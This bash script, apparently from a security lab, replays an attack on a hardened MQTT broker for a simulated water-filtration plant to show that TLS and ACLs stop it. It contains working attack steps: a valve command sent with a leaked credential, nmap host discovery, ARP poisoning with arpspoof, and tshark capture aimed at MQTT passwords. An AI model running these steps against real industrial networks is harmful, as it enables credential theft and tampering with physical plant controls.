#!/usr/bin/env bash
# The same attack against the safe broker (TLS on 8883 + ACL). It should get nowhere.
export PORT="${PORT:-8883}"
source "$(dirname "$0")/lib.sh"
B="$(broker_ip)"; ME="$(my_ip)"
CA="${MQTT_CA_CERT:-/certs/ca.crt}"

read_valve() {
  timeout 5 mosquitto_sub -h "$BROKER_HOST" -p "$PORT" --cafile "$CA" \
    -u scada_user -P 'secure_scada_2024!' \
    -t 'ibis/water_filtration/components/inlet_valve/state' -C 1 2>/dev/null || echo "?"
}

# --- FIX 2 first, on a clean network (no MITM to disturb our own reads) -------------------
rule "FIX 2 (ACL) — even a leaked credential cannot send a command it has no right to"
echo "  inlet_valve before: $(read_valve)   (0 = closed)"
echo "  try to open it with the leaked simulator_user credential:"
echo "  \$ mosquitto_pub -u simulator_user -t .../commands/valve/inlet -m 1"
mosquitto_pub -h "$BROKER_HOST" -p "$PORT" --cafile "$CA" \
  -u simulator_user -P 'secure_sim_2024!' \
  -t 'ibis/water_filtration/commands/valve/inlet' -m '1' -q 1 >/dev/null 2>&1 || true
sleep 2
echo "  inlet_valve after:  $(read_valve)   (still 0 — the broker dropped the command)"
echo "  simulator_user may publish STATE, not COMMANDS; the broker acknowledges the packet"
echo "  but never delivers it, so the plant never sees it."

# --- FIX 1: the sniff. Do it last; it poisons ARP, so run no clean reads after it ---------
rule "FIX 1 (TLS) — the same sniff against the encrypted broker (port $PORT)"
PCAP="$OUT/capture-safe.pcap"
mapfile -t CLIENTS < <(nmap -sn -n --max-retries 1 "$(subnet)" 2>/dev/null \
    | awk '/Nmap scan report/{print $NF}' | tr -d '()' | grep -vE "^($B|$ME)$")
sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1 || true
for C in "${CLIENTS[@]}"; do
  arpspoof -i "$IFACE" -t "$C" "$B" >/dev/null 2>&1 &
  arpspoof -i "$IFACE" -t "$B" "$C" >/dev/null 2>&1 &
done
sleep 2
tshark -i "$IFACE" -f "tcp port $PORT" -a duration:12 -w "$PCAP" >/dev/null 2>&1 || true
pkill arpspoof >/dev/null 2>&1 || true   # SIGTERM: arpspoof restores the real ARP entries
creds=$(tshark -r "$PCAP" -Y 'mqtt.msgtype==1 && mqtt.passwd' 2>/dev/null | wc -l)
tls=$(tshark -r "$PCAP" -Y 'tls.handshake' 2>/dev/null | wc -l)
echo "  readable MQTT passwords captured: $creds"
echo "  TLS handshake records captured:   $tls   (that is all the wire reveals now)"
echo
echo "  TLS stopped the credential theft; the ACL stopped the misuse. Defense in depth."
